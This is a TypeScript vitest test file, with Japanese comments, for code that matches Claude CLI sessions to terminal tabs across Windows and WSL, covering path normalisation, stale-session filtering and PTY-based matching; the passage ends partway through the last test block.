import { describe, it, expect, vi, beforeEach } from 'vitest';

vi.mock('@tauri-apps/api/core', () => ({
  invoke: vi.fn(),
}));

import { invoke } from '@tauri-apps/api/core';
import {
  agentStateFromStatus,
  isShellStatus,
  normalizeCwd,
  tabCwdForMatch,
  matchSessionsToTabs,
  nextAgentStateFromSession,
  collectWslDistros,
  type ClaudeSession,
  shouldPollWsl,
  isSessionId,
  SESSION_STALE_MS,
  sessionLastActiveAt,
  freshSessions,
  matchesHomeRelative,
  tabDistro,
  cwdMatches,
  adoptableTabIds,
  coveredTabIds,
  listClaudeSessions,
  relaunchedSessionCandidates,
  relaunchedSessionTabs,
  claudeTranscriptExists,
  pendingForkChecks,
  type RelaunchTab,
} from './claudeSessions';

describe('agentStateFromStatus', () => {
  it('1: waiting → blocked（応答待ち）', () => {
    expect(agentStateFromStatus('waiting')).toBe('blocked');
  });

  it('2: busy → working', () => {
    expect(agentStateFromStatus('busy')).toBe('working');
  });

  it('3: shell → working（コマンド実行中も「動いている」として統合する）', () => {
    expect(agentStateFromStatus('shell')).toBe('working');
  });

  it('4: idle → idle', () => {
    expect(agentStateFromStatus('idle')).toBe('idle');
  });

  it('5: 未知の値は undefined（画面判定へフォールバックさせる）', () => {
    expect(agentStateFromStatus('brand-new-status')).toBeUndefined();
    expect(agentStateFromStatus(undefined)).toBeUndefined();
  });

  it('6: done は status からは決まらない（Claude 側に存在しないため）', () => {
    const states = ['waiting', 'busy', 'shell', 'idle'].map(agentStateFromStatus);
    expect(states).not.toContain('done');
  });
});

describe('isShellStatus', () => {
  it('7: shell のときだけ true', () => {
    expect(isShellStatus('shell')).toBe(true);
    expect(isShellStatus('busy')).toBe(false);
    expect(isShellStatus(undefined)).toBe(false);
  });
});

describe('nextAgentStateFromSession', () => {
  it('26: working / blocked はそのまま反映される', () => {
    expect(nextAgentStateFromSession('idle', 'busy', false)).toBe('working');
    expect(nextAgentStateFromSession('working', 'waiting', false)).toBe('blocked');
    expect(nextAgentStateFromSession('idle', 'shell', false)).toBe('working');
  });

  it('27: working → idle の遷移は done になる（処理が完了した）', () => {
    expect(nextAgentStateFromSession('working', 'idle', false)).toBe('done');
  });

  it('28: done は idle が続いても維持される（見るまで消さない）', () => {
    expect(nextAgentStateFromSession('done', 'idle', false)).toBe('done');
  });

  it('29: アクティブタブでは done にせず idle にする', () => {
    expect(nextAgentStateFromSession('working', 'idle', true)).toBe('idle');
    expect(nextAgentStateFromSession('done', 'idle', true)).toBe('idle');
  });

  it('30: blocked → idle は done にしない（ダイアログのキャンセル等で誤検出しないため）', () => {
    expect(nextAgentStateFromSession('blocked', 'idle', false)).toBe('idle');
  });

  it('31: idle が続いても done にはならない', () => {
    expect(nextAgentStateFromSession('idle', 'idle', false)).toBe('idle');
    expect(nextAgentStateFromSession(undefined, 'idle', false)).toBe('idle');
  });

  it('32: 未知の status では前の状態を保つ（勝手に消さない）', () => {
    expect(nextAgentStateFromSession('working', 'brand-new', false)).toBe('working');
    expect(nextAgentStateFromSession('blocked', undefined, false)).toBe('blocked');
  });
});

describe('collectWslDistros', () => {
  it('33: -d の次の値を distro として集める', () => {
    const tabs = [
      { args: ['-d', 'Ubuntu-22.04', '--cd', '/home/me'] },
      { args: ['-d', 'Debian'] },
    ];
    expect(collectWslDistros(tabs).sort()).toEqual(['Debian', 'Ubuntu-22.04']);
  });

  it('34: 重複は 1 つにまとめる', () => {
    const tabs = [{ args: ['-d', 'Ubuntu-22.04'] }, { args: ['-d', 'Ubuntu-22.04'] }];
    expect(collectWslDistros(tabs)).toEqual(['Ubuntu-22.04']);
  });

  it('35: WSL タブが無ければ空（停止中の WSL を起こさないため重要）', () => {
    expect(collectWslDistros([{ args: ['-NoLogo'] }, {}])).toEqual([]);
  });

  it('36: -d が末尾で値が無いときは無視する', () => {
    expect(collectWslDistros([{ args: ['-d'] }])).toEqual([]);
  });
});

describe('normalizeCwd', () => {
  it('8: Windows パスは区切りを統一し小文字化する', () => {
    expect(normalizeCwd('C:\\Users\\Me\\Dev')).toBe('c:/users/me/dev');
  });

  it('9: Windows パスの大小差は同一視される', () => {
    expect(normalizeCwd('C:\\Users\\Me')).toBe(normalizeCwd('c:/users/me'));
  });

  it('10: Linux パスは大小を区別する（別ディレクトリを同一視しないため）', () => {
    expect(normalizeCwd('/home/me/Dev')).toBe('/home/me/Dev');
    expect(normalizeCwd('/home/me/Dev')).not.toBe(normalizeCwd('/home/me/dev'));
  });

  it('11: 末尾の区切りは落とす', () => {
    expect(normalizeCwd('/home/me/dev/')).toBe('/home/me/dev');
    expect(normalizeCwd('C:\\Users\\Me\\')).toBe('c:/users/me');
  });

  it('12: undefined / 空文字は null（照合対象から外す）', () => {
    expect(normalizeCwd(undefined)).toBeNull();
    expect(normalizeCwd('')).toBeNull();
    expect(normalizeCwd('   ')).toBeNull();
  });
});

describe('tabCwdForMatch', () => {
  it('13: WSL タブは --cd の Linux パスを優先する', () => {
    const tab = {
      id: 't1',
      cwd: 'C:\\Users\\me',
      args: ['-d', 'Ubuntu-22.04', '--cd', '/home/me/dev'],
    };
    expect(tabCwdForMatch(tab)).toBe('/home/me/dev');
  });

  it('14: --cd が ~ のときは解決できないので cwd に戻る', () => {
    const tab = { id: 't1', cwd: 'C:\\Users\\me', args: ['--cd', '~'] };
    expect(tabCwdForMatch(tab)).toBe('c:/users/me');
  });

  it('15: --cd が無ければ cwd を使う', () => {
    expect(tabCwdForMatch({ id: 't1', cwd: 'C:\\dev' })).toBe('c:/dev');
  });

  it('16: cwd も引数も無ければ null', () => {
    expect(tabCwdForMatch({ id: 't1' })).toBeNull();
  });
});

describe('matchSessionsToTabs', () => {
  const sessionA: ClaudeSession = {
    pid: 1,
    sessionId: 'sess-a',
    cwd: 'C:\\dev\\alpha',
    status: 'busy',
    startedAt: 100,
  };
  const sessionB: ClaudeSession = {
    pid: 2,
    sessionId: 'sess-b',
    cwd: 'C:\\dev\\beta',
    status: 'idle',
    startedAt: 200,
  };

  it('17: セッション ID が一致するタブへ結びつける', () => {
    const tabs = [{ id: 't1', claudeSessionId: 'sess-b' }];

    const m = matchSessionsToTabs([sessionA, sessionB], tabs);

    expect(m.get('t1')).toBe(sessionB);
  });

  it('18: ID 一致は cwd より優先される（同じ cwd でも取り違えない）', () => {
    // 2 タブとも cwd が同じだが、t2 は ID を持っている
    const tabs = [
      { id: 't1', cwd: 'C:\\dev\\alpha' },
      { id: 't2', cwd: 'C:\\dev\\alpha', claudeSessionId: 'sess-a' },
    ];

    const m = matchSessionsToTabs([sessionA], tabs);

    expect(m.get('t2')).toBe(sessionA);
    expect(m.has('t1')).toBe(false);
  });

  it('19: 手動起動タブ（ID なし）は cwd 一致で結びつける', () => {
    const tabs = [{ id: 't1', cwd: 'C:\\dev\\beta' }];

    const m = matchSessionsToTabs([sessionA, sessionB], tabs);

    expect(m.get('t1')).toBe(sessionB);
  });

  it('20: cwd の大小差があっても Windows パスなら結びつく', () => {
    const tabs = [{ id: 't1', cwd: 'c:/DEV/Alpha' }];

    const m = matchSessionsToTabs([sessionA], tabs);

    expect(m.get('t1')).toBe(sessionA);
  });

  it('21: 同じ cwd に複数タブがあるとき 1 セッションは 1 タブにだけ割り当てる', () => {
    const tabs = [
      { id: 't1', cwd: 'C:\\dev\\alpha' },
      { id: 't2', cwd: 'C:\\dev\\alpha' },
    ];

    const m = matchSessionsToTabs([sessionA], tabs);

    expect(m.size).toBe(1);
  });

  it('22: cwd を持たないセッションは割り当てない', () => {
    const noCwd: ClaudeSession = { pid: 9, sessionId: 'sess-x', status: 'busy' };
    const tabs = [{ id: 't1' }];

    expect(matchSessionsToTabs([noCwd], tabs).size).toBe(0);
  });

  it('23: WSL タブは --cd の Linux パスでセッションと結びつく', () => {
    const wslSession: ClaudeSession = {
      pid: 3,
      sessionId: 'sess-w',
      cwd: '/home/me/dev/app',
      status: 'waiting',
      distro: 'Ubuntu-22.04',
      startedAt: 300,
    };
    const tabs = [{ id: 't1', args: ['-d', 'Ubuntu-22.04', '--cd', '/home/me/dev/app'] }];

    const m = matchSessionsToTabs([wslSession], tabs);

    expect(m.get('t1')).toBe(wslSession);
  });

  it('24: 該当なしのときは空', () => {
    const tabs = [{ id: 't1', cwd: 'C:\\dev\\other' }];
    expect(matchSessionsToTabs([sessionA], tabs).size).toBe(0);
  });

  it('25: 開始が早いセッションから順に割り当てる', () => {
    // 同じ cwd に 2 セッション、タブも 2 つ。早い方が先に埋まる
    const older: ClaudeSession = { pid: 1, sessionId: 's-old', cwd: 'C:\\dev\\x', startedAt: 10 };
    const newer: ClaudeSession = { pid: 2, sessionId: 's-new', cwd: 'C:\\dev\\x', startedAt: 20 };
    const tabs = [
      { id: 't1', cwd: 'C:\\dev\\x' },
      { id: 't2', cwd: 'C:\\dev\\x' },
    ];

    const m = matchSessionsToTabs([newer, older], tabs);

    expect(m.get('t1')).toBe(older);
    expect(m.get('t2')).toBe(newer);
  });
});

describe('shouldPollWsl', () => {
  // WSL 側は `\wsl.localhost\` = 9P 越しで高く、停止した WSL を起こしてしまう。
  // 毎回触ると WSL が眠れないため、Windows 側より間引く。
  it('初回は必ず見に行く（起動直後の取りこぼしを避ける）', () => {
    expect(shouldPollWsl(0)).toBe(true);
  });

  it('間引かれた回は見に行かない', () => {
    expect(shouldPollWsl(1)).toBe(false);
    expect(shouldPollWsl(2)).toBe(false);
    expect(shouldPollWsl(3)).toBe(false);
    expect(shouldPollWsl(4)).toBe(false);
  });

  it('N 回に 1 回だけ見に行く', () => {
    expect(shouldPollWsl(5)).toBe(true);
    expect(shouldPollWsl(10)).toBe(true);
  });

  it('2 秒間隔なら WSL アクセスは 10 秒に 1 回になる', () => {
    const ticks = 30; // 60 秒ぶん
    const polls = Array.from({ length: ticks }, (_, i) => shouldPollWsl(i)).filter(Boolean).length;
    expect(polls).toBe(6); // 60 秒 / 10 秒
  });

  it('everyN=1 を渡せば毎回見に行く（間引きを無効化できる）', () => {
    expect(shouldPollWsl(1, 1)).toBe(true);
    expect(shouldPollWsl(2, 1)).toBe(true);
  });
});

describe('freshSessions', () => {
  // WSL では claude が強制終了するとセッションファイルが残る。実機に 2〜4 ヶ月前の
  // 死んだ json が 25 件あり、kind / entrypoint では 1 件も落とせない。
  // 時間だけが判別材料なので、この関数が機能全体の安全性を単独で支えている。
  const NOW = 1_000_000_000_000;

  it('37: updatedAt が新しいセッションは残る', () => {
    const live: ClaudeSession = { sessionId: 's', cwd: '/home/me', startedAt: 1, updatedAt: NOW - 1000 };
    expect(freshSessions([live], NOW)).toEqual([live]);
  });

  it('38: updatedAt が無くても startedAt で判定できる（古い形式のファイル向け）', () => {
    const started: ClaudeSession = { sessionId: 's', cwd: '/home/me', startedAt: NOW - 1000 };
    expect(freshSessions([started], NOW)).toEqual([started]);
  });

  it('39: updatedAt も startedAt も無いセッションは落とす（鮮度を判定できないため）', () => {
    const unknown: ClaudeSession = { sessionId: 's', cwd: '/home/me' };
    expect(freshSessions([unknown], NOW)).toEqual([]);
  });

  it('40: 3 日を超えた亡霊は落とす', () => {
    const ghost: ClaudeSession = { sessionId: 's', cwd: '/home/me', updatedAt: NOW - SESSION_STALE_MS - 1 };
    expect(freshSessions([ghost], NOW)).toEqual([]);
  });

  it('41: しきい値の境界（ちょうど 3 日）は残す', () => {
    const edge: ClaudeSession = { sessionId: 's', cwd: '/home/me', updatedAt: NOW - SESSION_STALE_MS };
    expect(freshSessions([edge], NOW)).toEqual([edge]);
  });

  it('42: updatedAt は startedAt より優先される（起動は古いが動き続けているセッション）', () => {
    const longRunning: ClaudeSession = {
      sessionId: 's',
      cwd: '/home/me',
      startedAt: NOW - SESSION_STALE_MS * 10,
      updatedAt: NOW - 1000,
    };
    expect(sessionLastActiveAt(longRunning)).toBe(NOW - 1000);
    expect(freshSessions([longRunning], NOW)).toEqual([longRunning]);
  });

  it('43: now より未来のセッションは落とさない（WSL ゲスト側のクロックずれで機能を殺さない）', () => {
    const future: ClaudeSession = { sessionId: 's', cwd: '/home/me', updatedAt: NOW + 60_000 };
    expect(freshSessions([future], NOW)).toEqual([future]);
  });

  it('44: maxAgeMs は差し替えられる（内部で Date.now() を呼ばない純関数）', () => {
    const s: ClaudeSession = { sessionId: 's', cwd: '/home/me', updatedAt: NOW - 5000 };
    expect(freshSessions([s], NOW, 1000)).toEqual([]);
    expect(freshSessions([s], NOW, 10_000)).toEqual([s]);
  });
});

describe('matchesHomeRelative', () => {
  // WSL お気に入りの既定引数が `--cd ~` なので、ここを解決できないと
  // WSL の既定お気に入りではセッションが一度も紐付かない。
  it('45: ~ は /home/<user> に一致する', () => {
    expect(matchesHomeRelative('~', '/home/me')).toBe(true);
  });

  it('46: ~ は /root にも一致する（root ユーザーの distro）', () => {
    expect(matchesHomeRelative('~', '/root')).toBe(true);
  });

  it('47: ~/dev/foo は /home/me/dev/foo に一致する', () => {
    expect(matchesHomeRelative('~/dev/foo', '/home/me/dev/foo')).toBe(true);
    expect(matchesHomeRelative('~/dev/foo', '/root/dev/foo')).toBe(true);
  });

  it('48: ~/dev/foo は /home/me/other/foo には一致しない', () => {
    expect(matchesHomeRelative('~/dev/foo', '/home/me/other/foo')).toBe(false);
  });

  it('49: ~ は /home/me/sub には一致しない（ホーム直下だけを指すため）', () => {
    expect(matchesHomeRelative('~', '/home/me/sub')).toBe(false);
  });

  it('50: 末尾のスラッシュ差は無視する', () => {
    expect(matchesHomeRelative('~/dev/foo', '/home/me/dev/foo/')).toBe(true);
  });

  it('51: ~ 始まりでなければ false（この関数は ~ 専用）', () => {
    expect(matchesHomeRelative('/home/me', '/home/me')).toBe(false);
  });

  it('52: ~other（別ユーザーのホーム）は解決しない', () => {
    expect(matchesHomeRelative('~other', '/home/other')).toBe(false);
  });

  it('53: ホームを逆算できないパス（カスタムホーム）は false（安全側に倒す）', () => {
    expect(matchesHomeRelative('~', '/mnt/data/me')).toBe(false);
    expect(matchesHomeRelative('~', 'C:\\Users\\me')).toBe(false);
  });
});

describe('tabDistro', () => {
  it('54: -d の値を distro として返す', () => {
    const tab = { id: 't1', shell: 'wsl.exe', args: ['-d', 'Ubuntu-22.04', '--cd', '~'] };
    expect(tabDistro(tab)).toBe('Ubuntu-22.04');
  });

  it('55: -d が無ければ undefined（既定 distro / Windows 側）', () => {
    expect(tabDistro({ shell: 'wsl.exe', args: ['--cd', '~'] })).toBeUndefined();
    expect(tabDistro({ shell: 'nu' })).toBeUndefined();
  });
});

describe('cwdMatches', () => {
  it('56: distro が違えば同じ Linux パスでも一致しない（どの distro にも /home/me/dev はある）', () => {
    const tab = { id: 't1', shell: 'wsl.exe', args: ['-d', 'Debian', '--cd', '/home/me/dev'] };
    expect(cwdMatches(tab, { cwd: '/home/me/dev', distro: 'Ubuntu-22.04' })).toBe(false);
    expect(cwdMatches(tab, { cwd: '/home/me/dev', distro: 'Debian' })).toBe(true);
  });

  it('57: Windows 同士（distro が両方 undefined）は一致する', () => {
    expect(cwdMatches({ id: 't1', cwd: 'C:\\dev\\alpha' }, { cwd: 'C:\\dev\\Alpha' })).toBe(true);
  });

  it('58: WSL タブ（-d 無し）と Windows セッションは一致しない', () => {
    const tab = { id: 't1', shell: 'wsl.exe', cwd: 'C:\\dev\\alpha', args: ['--cd', '/home/me'] };
    expect(cwdMatches(tab, { cwd: 'C:\\dev\\alpha' })).toBe(false);
  });

  it('59: Windows タブと WSL セッションは一致しない', () => {
    const tab = { id: 't1', cwd: 'C:\\dev\\alpha' };
    expect(cwdMatches(tab, { cwd: 'C:\\dev\\alpha', distro: 'Ubuntu-22.04' })).toBe(false);
  });

  it('60: --cd ~ の WSL タブはホームを解決して一致する（既定お気に入りの疎通）', () => {
    const tab = {
      id: 't1',
      shell: 'wsl.exe',
      cwd: 'C:\\Users\\me',
      args: ['-d', 'Ubuntu-22.04', '--cd', '~'],
    };
    expect(cwdMatches(tab, { cwd: '/home/me', distro: 'Ubuntu-22.04' })).toBe(true);
    expect(cwdMatches(tab, { cwd: '/home/me/dev', distro: 'Ubuntu-22.04' })).toBe(false);
  });

  it('61: --cd ~ のタブは Windows 側の cwd へフォールバックしない（tabCwdForMatch との違い）', () => {
    // tabCwdForMatch は ~ を解決できないので cwd に戻るが、それを resume の根拠にすると
    // Linux で動いている claude を Windows のパスで一致させてしまう
    const tab = { id: 't1', shell: 'wsl.exe', cwd: 'C:\\Users\\me', args: ['--cd', '~'] };
    expect(tabCwdForMatch(tab)).toBe('c:/users/me');
    expect(cwdMatches(tab, { cwd: 'C:\\Users\\me' })).toBe(false);
  });

  it('62: cwd を持たないセッションとは一致しない', () => {
    expect(cwdMatches({ id: 't1', cwd: 'C:\\dev' }, {})).toBe(false);
  });
});

describe('adoptableTabIds', () => {
  const tabsOf = (...ids: string[]) => ids.map((id) => ({ id, cwd: 'C:\\dev\\x' }));
  const sessionAt = (sessionId: string, startedAt: number): ClaudeSession => ({
    sessionId,
    cwd: 'C:\\dev\\x',
    startedAt,
  });

  it('63: 同一 cwd にセッション 2 件・タブ 1 枚では採用しない（どちらの会話か決められない）', () => {
    const sessions = [sessionAt('s1', 10), sessionAt('s2', 20)];
    const tabs = tabsOf('t1');
    const matches = matchSessionsToTabs(sessions, tabs);

    expect(matches.has('t1')).toBe(true); // 表示は従来どおり付く
    expect(adoptableTabIds(sessions, tabs, matches).has('t1')).toBe(false);
  });

  it('64: セッション 1 件・タブ 2 枚でも採用しない（どのタブが動かしているか分からない）', () => {
    const sessions = [sessionAt('s1', 10)];
    const tabs = tabsOf('t1', 't2');
    const matches = matchSessionsToTabs(sessions, tabs);

    expect(adoptableTabIds(sessions, tabs, matches).size).toBe(0);
  });

  it('65: 厳密な 1 対 1 なら採用する', () => {
    const sessions = [sessionAt('s1', 10)];
    const tabs = tabsOf('t1');
    const matches = matchSessionsToTabs(sessions, tabs);

    expect([...adoptableTabIds(sessions, tabs, matches)]).toEqual(['t1']);
  });

  it('66: 別ディレクトリのセッションは 1 対 1 の判定に影響しない', () => {
    const other: ClaudeSession = { sessionId: 's2', cwd: 'C:\\dev\\other', startedAt: 20 };
    const sessions = [sessionAt('s1', 10), other];
    const tabs = tabsOf('t1');
    const matches = matchSessionsToTabs(sessions, tabs);

    expect(adoptableTabIds(sessions, tabs, matches).has('t1')).toBe(true);
  });

  it('67: ID 一致で結びついたタブ（racker 発番）は条件を問わず常に含む', () => {
    const sessions = [sessionAt('sess-a', 10), sessionAt('sess-b', 20)];
    const tabs = [{ id: 't1', cwd: 'C:\\dev\\x', claudeSessionId: 'sess-a' }];
    const matches = matchSessionsToTabs(sessions, tabs);

    // 同一 cwd にセッションが 2 件あっても、自分が発番した ID との一致は取り違えようがない
    expect(adoptableTabIds(sessions, tabs, matches).has('t1')).toBe(true);
  });

  it('68: ID 一致のタブと、そのセッションは他タブの 1 対 1 判定から除かれる', () => {
    const sessions = [sessionAt('sess-a', 10), sessionAt('s2', 20)];
    const tabs = [
      { id: 't1', cwd: 'C:\\dev\\x', claudeSessionId: 'sess-a' },
      { id: 't2', cwd: 'C:\\dev\\x' },
    ];
    const matches = matchSessionsToTabs(sessions, tabs);

    // t1 は ID で確定 → 残るのは s2 と t2 だけなので t2 も 1 対 1 が成立する
    expect([...adoptableTabIds(sessions, tabs, matches)].sort()).toEqual(['t1', 't2']);
  });

  it('69: racker 起動前から動いていたセッションでも、厳密な 1 対 1 なら採用する', () => {
    // 「別ターミナルで先に claude を動かしておき、後から同じフォルダで racker のタブを開く」
    // という使い方を潰さないため、セッションの開始時刻による条件は持たない
    const ancient = sessionAt('s-old', 1);
    const tabs = tabsOf('t1');
    const matches = matchSessionsToTabs([ancient], tabs);

    expect(adoptableTabIds([ancient], tabs, matches).has('t1')).toBe(true);
  });

  it('70: 照合できなかったタブは含まれない', () => {
    const sessions = [sessionAt('s1', 10)];
    const tabs = [
      { id: 't1', cwd: 'C:\\dev\\x' },
      { id: 't2', cwd: 'C:\\dev\\other' },
    ];
    const matches = matchSessionsToTabs(sessions, tabs);

    expect(adoptableTabIds(sessions, tabs, matches).has('t2')).toBe(false);
  });

  it('71: WSL タブは distro が一致するセッションとだけ 1 対 1 を数える', () => {
    const ubuntu: ClaudeSession = {
      sessionId: 's-u',
      cwd: '/home/me/dev',
      distro: 'Ubuntu-22.04',
      startedAt: 10,
    };
    const debian: ClaudeSession = {
      sessionId: 's-d',
      cwd: '/home/me/dev',
      distro: 'Debian',
      startedAt: 20,
    };
    const tabs = [
      { id: 't1', shell: 'wsl.exe', args: ['-d', 'Ubuntu-22.04', '--cd', '/home/me/dev'] },
    ];
    const matches = matchSessionsToTabs([ubuntu, debian], tabs);

    // 同じ Linux パスの別 distro セッションは候補に数えないので 1 対 1 が成立する
    expect(matches.get('t1')).toBe(ubuntu);
    expect(adoptableTabIds([ubuntu, debian], tabs, matches).has('t1')).toBe(true);
  });
});

describe('matchSessionsToTabs / adoptableTabIds — ステージ 0（claude を起動した PTY の一致）', () => {
  /** 同じフォルダ（fundit-wsl）で開いた WSL タブ。PTY の id はタブごとに違う */
  const wslTab = (id: string) => ({
    id,
    shell: 'wsl.exe',
    args: ['-d', 'Ubuntu', '--cd', '/home/me/fundit-wsl'],
    ptyId: `pty-${id}`,
  });
  const session = (over: Partial<ClaudeSession>): ClaudeSession => ({
    sessionId: 's-sub',
    cwd: '/home/me/fundit-wsl/gendama',
    distro: 'Ubuntu',
    startedAt: 10,
    ...over,
  });

  it('同じフォルダにタブが 4 枚あっても、サブフォルダで動く claude は起動した PTY のタブに結びつき、採用される', () => {
    const tabs = ['t1', 't2', 't3', 't4'].map(wslTab);
    const sub = session({ ptyId: 'pty-t3' });

    const matches = matchSessionsToTabs([sub], tabs);

    expect([...matches]).toEqual([['t3', sub]]);
    expect([...adoptableTabIds([sub], tabs, matches)]).toEqual(['t3']);
  });

  it('ptyId が一致すれば cwd が違っても採用し、同じフォルダの他のタブはそのセッションを cwd で掴まない', () => {
    const tabs = [
      { id: 't1', cwd: 'C:\\dev\\x', shell: 'nu', ptyId: 'pty-1' },
      { id: 't2', cwd: 'C:\\dev\\other', shell: 'nu', ptyId: 'pty-2' },
    ];
    // t2 で `cd C:\dev\x` してから起動した claude（cwd は t1 と同じ）
    const moved: ClaudeSession = { sessionId: 's1', cwd: 'C:\\dev\\x', startedAt: 10, ptyId: 'pty-2' };

    const matches = matchSessionsToTabs([moved], tabs);

    expect(matches.get('t2')).toBe(moved);
    expect(matches.has('t1')).toBe(false);
    expect([...adoptableTabIds([moved], tabs, matches)]).toEqual(['t2']);
  });

  it('PTY で確定した組は、同じフォルダの残りのタブの 1 対 1 判定を崩さない', () => {
    const tabs = [wslTab('t1'), wslTab('t2')];
    const byPty = session({ sessionId: 's-pty', ptyId: 'pty-t1' });
    // PTY を突き止められなかった claude（古い claude 等）。フォルダはタブと同じ
    const legacy = session({ sessionId: 's-old', cwd: '/home/me/fundit-wsl', startedAt: 20 });

    const matches = matchSessionsToTabs([byPty, legacy], tabs);

    expect(matches.get('t1')).toBe(byPty);
    expect(matches.get('t2')).toBe(legacy);
    expect([...adoptableTabIds([byPty, legacy], tabs, matches)].sort()).toEqual(['t1', 't2']);
  });

  it('ptyId を持つがどのタブとも一致しないセッションは、cwd 照合の対象にならず採用の集計にも数えない', () => {
    const tabs = [wslTab('t1')];
    // 同じ PTY の `claude -p`、PTY の id がまだタブに反映されていない間、別の側のタブの PTY から
    // 起動した claude など。フォルダはタブと同じ。閉じたタブの claude は Rust が ptyId を
    // 返さないので、こうはならず従来どおり cwd 照合になる
    const orphan = session({ sessionId: 's-orphan', cwd: '/home/me/fundit-wsl', ptyId: 'pty-closed' });
    const legacy = session({ sessionId: 's-old', cwd: '/home/me/fundit-wsl', startedAt: 20 });

    expect(matchSessionsToTabs([orphan], tabs).size).toBe(0);

    const matches = matchSessionsToTabs([orphan, legacy], tabs);
    expect(matches.get('t1')).toBe(legacy);
    // orphan を候補に数えないので、1 対 1 が成立する
    expect(adoptableTabIds([orphan, legacy], tabs, matches).has('t1')).toBe(true);
  });

  // null は Rust の None が紛れ込んだ場合。null 同士も一致とみなさない
  it.each([undefined, null])('ptyId が %s のセッションとタブは、ステージ 0 では結びつかない', (ptyId) => {
    const tabs = [{ id: 't1', cwd: 'C:\\dev\\x', shell: 'nu', ptyId: ptyId as unknown as string }];
    // cwd も違うので、ステージ 0 で結びつかなければどこにも付かない
    const other = { sessionId: 's1', cwd: 'C:\\dev\\other', startedAt: 10, ptyId } as unknown as ClaudeSession;

    expect(matchSessionsToTabs([other], tabs).size).toBe(0);
  });

  it('Windows タブの ptyId を持つ WSL のセッション（タブで `wsl` と打って起動した claude）は、結びつかず採用もされない', () => {
    // Windows タブのシェルは WSLENV 経由で RACKER_PTY_ID を WSL へ渡すので、同じ目印が届く
    const tabs = [{ id: 'win', cwd: 'C:\\dev\\x', shell: 'nu', ptyId: 'pty-win' }];
    const wsl = session({ ptyId: 'pty-win' });

    const matches = matchSessionsToTabs([wsl], tabs);

    expect(matches.size).toBe(0);
    expect(adoptableTabIds([wsl], tabs, matches).size).toBe(0);
  });

  it('WSL タブの ptyId を持つ Windows のセッション（interop で起動した claude.exe）も結びつかない', () => {
    const tabs = [wslTab('t1')];
    const win: ClaudeSession = { sessionId: 's-win', cwd: 'C:\\dev\\x', startedAt: 10, ptyId: 'pty-t1' };

    expect(matchSessionsToTabs([win], tabs).size).toBe(0);
  });

  it('matches に側の違う組が入っていても、PTY の一致を理由に無条件では採用しない', () => {
    const tabs = [{ id: 'win', cwd: 'C:\\dev\\x', shell: 'nu', ptyId: 'pty-win' }];
    const wsl = session({ sessionId: 's-other', ptyId: 'pty-win' });

    // matchSessionsToTabs の経路では起きないが、isPtyBound の条件を matchByPty とそろえたことを確かめる
    expect(adoptableTabIds([wsl], tabs, new Map([['win', wsl]])).size).toBe(0);
  });

  it('同じ PTY に候補が複数あれば、タブに記録した ID のものを選ぶ', () => {
    const tabs = [{ ...wslTab('t1'), claudeSessionId: 's-recorded' }];
    const outer = session({ sessionId: 's-outer', startedAt: 10, ptyId: 'pty-t1' });
    const recorded = session({ sessionId: 's-recorded', startedAt: 20, ptyId: 'pty-t1' });

    expect(matchSessionsToTabs([outer, recorded], tabs).get('t1')).toBe(recorded);
  });

  it('記録した ID の候補が無ければ、開始が最も早いもの（いちばん外側の claude）を選ぶ', () => {
    const tabs = [{ ...wslTab('t1'), claudeSessionId: 's-gone' }];
    const inner = session({ sessionId: 's-inner', startedAt: 20, ptyId: 'pty-t1' });
    const outer = session({ sessionId: 's-outer', startedAt: 10, ptyId: 'pty-t1' });
    const unknown = session({ sessionId: 's-unknown', startedAt: undefined, ptyId: 'pty-t1' });

    expect(matchSessionsToTabs([unknown, inner, outer], tabs).get('t1')).toBe(outer);
  });

  it('kind が interactive 以外（claude の中から起動した claude -p 等）は選ばない', () => {
    const tabs = [wslTab('t1')];
    const print = session({ sessionId: 's-print', startedAt: 5, kind: 'print', ptyId: 'pty-t1' });
    const interactive = session({ sessionId: 's-main', startedAt: 10, kind: 'interactive', ptyId: 'pty-t1' });

    expect(matchSessionsToTabs([print, interactive], tabs).get('t1')).toBe(interactive);
    // 対話の claude が無くても、interactive 以外は掴まない（cwd でも拾わない）
    expect(matchSessionsToTabs([print], tabs).size).toBe(0);
  });

  it('kind を書かない古い claude は対話とみなして結びつける', () => {
    const tabs = [wslTab('t1')];
    const old = session({ ptyId: 'pty-t1', kind: undefined });

    expect(matchSessionsToTabs([old], tabs).get('t1')).toBe(old);
  });

  it('ID 一致（ステージ 1）より ptyId 一致を優先する', () => {
    const tabs = [{ ...wslTab('t1'), claudeSessionId: 's-recorded' }];
    // 記録した会話は別の場所で動いていて、このタブの PTY では別の claude が動いている
    const recorded = session({ sessionId: 's-recorded', startedAt: 5 });
    const inPty = session({ sessionId: 's-in-pty', startedAt: 10, ptyId: 'pty-t1' });

    expect(matchSessionsToTabs([recorded, inPty], tabs).get('t1')).toBe(inPty);
  });

  it('記録した会話が別のタブの PTY で動いていれば、ID 一致でこのタブには結びつけない（2 か所で再開しない）', () => {
    const tabs = [{ ...wslTab('t1'), claudeSessionId: 's-recorded' }, wslTab('t2')];
    const recorded = session({ sessionId: 's-recorded', ptyId: 'pty-t2' });

    const matches = matchSessionsToTabs([recorded], tabs);

    expect(matches.get('t2')).toBe(recorded);
    expect(matches.has('t1')).toBe(false);
  });

});

describe('coveredTabIds', () => {
  const tabs = [
    { id: 'win', cwd: 'C:\\dev' },
    { id: 'wsl', shell: 'wsl.exe', args: ['-d', 'Ubuntu-22.04', '--cd', '~'] },
    { id: 'wsl-default', shell: 'wsl.exe', args: ['--cd', '~'] },
  ];

  it('72: 非 WSL タブは常に含まれる', () => {
    expect(coveredTabIds(tabs, []).has('win')).toBe(true);
    expect(coveredTabIds(tabs, ['Ubuntu-22.04']).has('win')).toBe(true);
  });

  it('73: WSL を間引いた tick では WSL タブが含まれない（誤って「消えた」と判断しないため）', () => {
    expect(coveredTabIds(tabs, []).has('wsl')).toBe(false);
  });

  it('74: 見に行った distro の WSL タブは含まれる', () => {
    expect(coveredTabIds(tabs, ['Ubuntu-22.04']).has('wsl')).toBe(true);
  });

  it('75: 別 distro しか見ていない tick では含まれない', () => {
    expect(coveredTabIds(tabs, ['Debian']).has('wsl')).toBe(false);
  });

  it('76: -d 無しの WSL タブは常に含まれない（distros に載せようがないため）', () => {
    expect(coveredTabIds(tabs, ['Ubuntu-22.04']).has('wsl-default')).toBe(false);
    expect(coveredTabIds(tabs, []).has('wsl-default')).toBe(false);
  });
});

describe('listClaudeSessions', () => {
  /** 実データと同じ UUID 形式。UUID でない ID は境界で捨てられる（isSessionId）。 */
  const SID = '3f359448-17ed-4b3c-add4-5d85007efc91';

  beforeEach(() => {
